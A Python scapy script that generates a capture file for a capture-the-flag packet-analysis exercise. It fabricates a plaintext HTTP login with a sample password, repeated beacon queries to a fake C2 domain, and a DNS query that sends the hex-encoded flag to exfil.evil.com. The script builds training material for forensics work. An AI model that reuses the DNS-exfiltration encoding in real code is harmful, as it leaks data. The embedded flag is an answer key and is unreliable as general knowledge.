"""
Generates capture.pcap for the Packet Capture Analysis room (deterministic, no
network — packets are written straight to the file). Re-run to rebuild:

    PYTHONPATH=<scapy> python make_pcap.py
"""
import os
from scapy.all import Ether, IP, TCP, UDP, DNS, DNSQR, Raw, wrpcap

HERE = os.path.dirname(os.path.abspath(__file__))
FLAG = "FLAG{dns_3xf1l_h3x}"

pkts = []


def dns_query(qname, src="10.0.0.5", dst="10.0.0.1", sport=40000):
    return Ether() / IP(src=src, dst=dst) / UDP(sport=sport, dport=53) / DNS(rd=1, qd=DNSQR(qname=qname))


# --- normal background DNS ---
for name in ["google.com", "google.com", "example.com", "ubuntu.com"]:
    pkts.append(dns_query(name))

# --- the leaked login over plaintext HTTP (POST body) ---
http = (b"POST /login HTTP/1.1\r\nHost: shop.local\r\n"
        b"Content-Type: application/x-www-form-urlencoded\r\n\r\n"
        b"username=jdoe&password=Summ3r!2024")
pkts.append(Ether() / IP(src="10.0.0.5", dst="93.184.216.34") /
            TCP(sport=51000, dport=80, flags="PA", seq=1) / Raw(load=http))

# --- C2 beacon: the same odd domain queried many times (most frequent qname) ---
for i in range(8):
    pkts.append(dns_query("cdn-telemetry.beacon-net.xyz", sport=40001 + i))

# --- DNS exfiltration: the flag hex-encoded as a subdomain label ---
hexflag = FLAG.encode().hex()
pkts.append(dns_query(f"{hexflag}.exfil.evil.com", sport=40100))

wrpcap(os.path.join(HERE, "capture.pcap"), pkts)
print(f"wrote capture.pcap: {len(pkts)} packets; exfil label = {hexflag}")
